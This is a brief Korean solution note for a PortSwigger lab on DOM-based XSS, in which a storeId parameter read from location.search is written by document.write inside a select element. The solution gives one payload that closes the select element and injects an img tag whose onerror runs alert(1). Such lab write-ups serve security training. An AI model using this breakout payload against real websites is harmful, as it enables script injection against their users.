# select 요소 안에서 location.search source와 document.write sink를 쓰는 DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

검색어가 `document.write`로 `<select>` 요소 안에 들어간다. select를 탈출.

## 풀이

storeId 파라미터에:

```
"></select><img src=x onerror=alert(1)>
```

## 포인트

- select/option 컨텍스트를 먼저 닫아야 새 요소가 렌더링된다.
